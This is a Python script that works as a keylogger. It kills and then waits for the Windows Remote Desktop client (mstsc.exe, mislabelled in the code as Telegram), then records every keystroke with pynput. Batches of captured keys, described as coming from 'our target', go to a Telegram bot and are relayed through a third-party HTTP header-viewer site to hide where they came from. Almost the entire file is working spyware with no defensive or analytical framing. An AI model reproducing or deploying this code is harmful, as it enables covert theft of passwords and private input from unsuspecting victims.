import psutil
import time
import os
from pynput import keyboard
import requests


# ------------------------Edit-------------------------

name = "Tuxify"
token = "YOUR_TELEGRAM"
chat_id = 0
value = 0

# -----------------------------------------------------


httpdebuger = "https://www.httpdebugger.com/tools/viewhttpheaders.aspx"
num = []


TELEGRAM_PROCESS_NAME = "mstsc.exe"  


def is_telegram_running():
    for proc in psutil.process_iter(['name']):
        if proc.info['name'] and proc.info['name'].lower() == TELEGRAM_PROCESS_NAME:
            return True
    return False


def close_telegram():
    for proc in psutil.process_iter(['name']):  
        if proc.info['name'] and proc.info['name'].lower() == TELEGRAM_PROCESS_NAME:
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except psutil.TimeoutExpired:
                proc.kill()


def after_telegram_opened():
    print(f"{TELEGRAM_PROCESS_NAME} Open")

        
    def send(data):

        api_telegram = f"https://api.telegram.org/bot{token}/sendMessage?chat_id={chat_id}&text=" + str(data)

        mypayload = {
            "UrlBox" : api_telegram ,
            "AgentBox" : "Mozilla Firefox",
            "VersionsList" : "HTTP/1.1",
            "MethodList" : "GET"
        }

        send_request = requests.post(f"{httpdebuger}" , data=mypayload)


    def keyboard_start():
        with keyboard.Listener(on_press=keyboard_log) as lstn:
            lstn.join()


    def keyboard_log(key):
        if type(key) == keyboard._win32.KeyCode:
            k = key.char
        else:
            k = str(key)
        

        num.append(k)
        if len(num) == value:
            send(f"{name} dear \nOur target has started typing, and we've got a new list👾.\n\n--> {num}")
            num.clear()


    keyboard_start()

# -------------------------------

# main runner

# -------------------------------

def main():
    if is_telegram_running():
        print(f"{TELEGRAM_PROCESS_NAME} Open")
        close_telegram()
        print(f"{TELEGRAM_PROCESS_NAME} Closed")

    print("Listener...")
    while True:
        if is_telegram_running():
            after_telegram_opened()
            break
        time.sleep(1) 

if __name__ == "__main__":
    main()
